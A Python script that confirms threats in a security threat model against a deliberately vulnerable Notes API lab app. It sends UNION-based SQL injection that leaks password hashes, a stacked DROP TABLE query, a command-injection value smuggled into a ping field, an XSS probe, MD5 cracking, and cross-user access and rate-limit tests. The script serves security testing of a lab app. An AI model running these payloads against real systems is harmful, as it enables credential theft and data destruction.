#!/usr/bin/env python3
"""Check each threat in the model against a running copy of the Notes API.

    # start the vulnerable app from the devsecops-pipeline repo, then:
    python verify/verify_threats.py http://127.0.0.1:5000

Each check prints CONFIRMED (the attack works), NOT CONFIRMED (the attack was
blocked) or a note when the threat cannot be tested over HTTP. Run it against a
fixed build to show which mitigations hold.

Only use this against systems you are authorized to test.
"""

from __future__ import annotations

import hashlib
import sys
import time

import requests

ALICE = {"Authorization": "Bearer token-alice"}
BOB = {"Authorization": "Bearer token-bob"}
TIMEOUT = 10
results: list[tuple[str, str, str]] = []


def record(tid: str, ok: bool | None, detail: str) -> None:
    status = "CONFIRMED" if ok else ("NOT CONFIRMED" if ok is False else "NOTE")
    results.append((tid, status, detail))
    print(f"{tid:4} {status:14} {detail}")


def t1_bola(base: str) -> None:
    mine = requests.get(f"{base}/notes/2", headers=BOB, timeout=TIMEOUT)
    theirs = requests.get(f"{base}/notes/2", headers=ALICE, timeout=TIMEOUT)
    ok = mine.status_code == 200 and theirs.status_code == 200 and theirs.json() == mine.json()
    record("T1", ok, f"Alice requests Bob's note 2 -> HTTP {theirs.status_code}")


def t2_sqli(base: str) -> tuple[bool, list[str]]:
    # notes has 4 columns (id, owner_id, title, body); users has id, name, password_hash
    payload = "0 UNION SELECT 1, id, name, password_hash FROM users LIMIT 1 OFFSET 1"
    r = requests.get(f"{base}/notes/{payload}", headers=ALICE, timeout=TIMEOUT)
    leaked = []
    if r.status_code == 200 and isinstance(r.json(), dict):
        leaked.append(str(r.json().get("body", "")))
    ok = bool(leaked) and len(leaked[0]) == 32
    record("T2", ok, f"UNION SELECT from users via /notes/<id> -> HTTP {r.status_code}"
                     + (f", leaked hash {leaked[0][:8]}..." if ok else ""))
    stacked = requests.get(f"{base}/notes/1; DROP TABLE notes", headers=ALICE, timeout=TIMEOUT)
    still_there = requests.get(f"{base}/notes/1", headers=ALICE, timeout=TIMEOUT).status_code == 200
    record("T2b", not still_there,
           f"stacked query '; DROP TABLE' -> HTTP {stacked.status_code}, notes table "
           f"{'still exists (sqlite3 runs one statement per execute)' if still_there else 'DROPPED'}")
    return ok, leaked


def t7_crack(leaked: list[str]) -> None:
    if not leaked:
        record("T7", None, "skipped: no hash leaked by T2")
        return
    wordlist = ["password", "123456", "alice123", "bob123", "letmein"]
    hit = next((w for w in wordlist if hashlib.md5(w.encode()).hexdigest() == leaked[0]), None)
    record("T7", hit is not None, f"unsalted MD5 cracked from a 5-word list: {hit!r}" if hit else "hash not cracked")


def t3_t4_command_injection(base: str) -> None:
    payload = {"host": "127.0.0.1; echo INJECTED-$((6*7))"}
    anon = requests.post(f"{base}/admin/ping", json=payload, timeout=TIMEOUT)
    record("T4", anon.status_code == 200, f"/admin/ping with no Authorization header -> HTTP {anon.status_code}")
    # Retry as the operator (user 1) so input validation is tested, not just the auth check
    for label, headers in (("anonymous", {}), ("operator", ALICE)):
        r = requests.post(f"{base}/admin/ping", json=payload, headers=headers, timeout=TIMEOUT)
        out = r.json().get("output", "") if r.headers.get("content-type", "").startswith("application/json") else ""
        if "INJECTED-42" in out:
            record("T3", True, f"shell metacharacters in 'host' executed a second command ({label})")
            return
    record("T3", False, f"injected command did not run, even as operator (HTTP {r.status_code})")


def t5_xss(base: str) -> None:
    probe = "<script>alert(1)</script>"
    r = requests.get(f"{base}/search", params={"q": probe}, headers=ALICE, timeout=TIMEOUT)
    reflected = probe in r.text and r.headers.get("content-type", "").startswith("text/html")
    record("T5", reflected, f"payload reflected unescaped as {r.headers.get('content-type')}" if reflected
           else f"payload escaped or not reflected (HTTP {r.status_code})")
    anon = requests.get(f"{base}/search", params={"q": probe}, timeout=TIMEOUT)
    record("T5b", None, f"same URL without a bearer header -> HTTP {anon.status_code}: a victim clicking a link "
                        "gets 401, because browsers never attach Authorization headers on navigation")


def t6_tokens(base: str) -> None:
    a = requests.get(f"{base}/notes/1", headers=ALICE, timeout=TIMEOUT).status_code
    time.sleep(1)
    b = requests.get(f"{base}/notes/1", headers=ALICE, timeout=TIMEOUT).status_code
    record("T6", a == b == 200, "the same static token keeps working; there is no expiry or revocation endpoint")


def t9_debug(base: str) -> None:
    r = requests.get(f"{base}/notes/1'", headers=ALICE, timeout=TIMEOUT)
    traceback = "Traceback" in r.text and "Werkzeug" in r.text
    leaks_source = "SELECT * FROM notes WHERE id" in r.text
    record("T9", traceback, f"malformed id -> HTTP {r.status_code} with interactive traceback"
           + (" showing source code" if leaks_source else "") if traceback
           else f"malformed id -> HTTP {r.status_code}, no traceback")
    c = requests.get(f"{base}/console", timeout=TIMEOUT)
    pin = "pin" in c.text.lower()
    record("T9b", None, f"/console -> HTTP {c.status_code}"
           + (", locked by the Werkzeug debugger PIN" if pin else ""))


def t12_rate(base: str) -> None:
    start, codes = time.time(), set()
    for i in range(100):
        codes.add(requests.get(f"{base}/notes/{i % 5 + 1}", headers=ALICE, timeout=TIMEOUT).status_code)
    elapsed = time.time() - start
    record("T12", 429 not in codes, f"100 requests in {elapsed:.1f}s, status codes seen: {sorted(codes)} (no 429)")


def main() -> int:
    if len(sys.argv) != 2:
        print(__doc__)
        return 2
    base = sys.argv[1].rstrip("/")
    requests.get(f"{base}/health", timeout=TIMEOUT).raise_for_status()
    t1_bola(base)
    _, leaked = t2_sqli(base)
    t7_crack(leaked)
    t3_t4_command_injection(base)
    t5_xss(base)
    t6_tokens(base)
    t9_debug(base)
    t12_rate(base)
    confirmed = sum(1 for _, s, _ in results if s == "CONFIRMED")
    print(f"\n{confirmed} confirmed, {sum(1 for _, s, _ in results if s == 'NOT CONFIRMED')} not confirmed")
    return 0


if __name__ == "__main__":
    sys.exit(main())
